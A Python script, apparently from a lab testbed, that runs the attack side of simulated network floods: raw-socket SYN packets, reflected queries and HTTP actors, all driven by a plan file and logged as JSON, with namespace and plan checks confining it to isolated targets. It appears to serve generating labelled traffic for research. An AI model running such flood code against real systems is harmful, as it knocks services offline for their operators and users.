"""Attack-only executor. Fixed isolated targets, bounded duration/rate, no public target option."""
import argparse
import asyncio
import json
from pathlib import Path
import random
import socket
import time
from mlp_common import (SERVER, check_plan, require_namespace, events, until, http_actor,
                        tcp_connect, syn_packet, reflected_query, log_json,
                        scheduled_events, synchronize_start, payload_size)


async def raw_actor(actor, plan, output):
    rng = random.Random(actor['seed'] + 37)
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    active = set()
    previous = None
    try:
        async for scheduled in scheduled_events(actor, plan, output):
            if actor['protocol'] == 'syn':
                if rng.random() < actor['complete_fraction'] and len(active) < 32:
                    task = asyncio.create_task(tcp_connect(actor['ip'], output, scheduled))
                    active.add(task)
                    task.add_done_callback(active.discard)
                    continue
                if previous is None or rng.random() >= actor['repeat_fraction']:
                    previous = syn_packet(actor['ip'], rng.randrange(20000, 60000), rng.getrandbits(32))
                packet, dst = previous, SERVER
            else:
                packet = reflected_query(actor['ip'], rng.randrange(65536), payload_size(actor, rng))
                dst = actor['ip']
            sock.sendto(packet, (dst, 0))
            log_json(output, {'time': time.time(), 'protocol': actor['protocol'],
                              'ip': actor['ip'], 'sent_bytes': len(packet),
                              'raw_syn_port': int.from_bytes(packet[20:22], 'big') if actor['protocol'] == 'syn' else None,
                              'raw_syn_seq': int.from_bytes(packet[24:28], 'big') if actor['protocol'] == 'syn' else None,
                              'schedule_lag': time.time() - scheduled})
        if active:
            await asyncio.gather(*active)
    finally:
        sock.close()


async def main(plan, path, plan_path=None):
    require_namespace('attack')
    if plan_path:
        await synchronize_start(plan, plan_path, 'attack')
    with Path(path).open('w', buffering=1) as output:
        await asyncio.gather(*(http_actor(a, plan, output) if a['protocol'] == 'http'
                               else raw_actor(a, plan, output)
                               for a in plan['actors'] if a['role'] == 'attack'))


if __name__ == '__main__':
    p = argparse.ArgumentParser()
    p.add_argument('--plan', required=True)
    p.add_argument('--output', required=True)
    a = p.parse_args()
    plan = json.loads(Path(a.plan).read_text())
    check_plan(plan)
    asyncio.run(main(plan, a.output, a.plan))
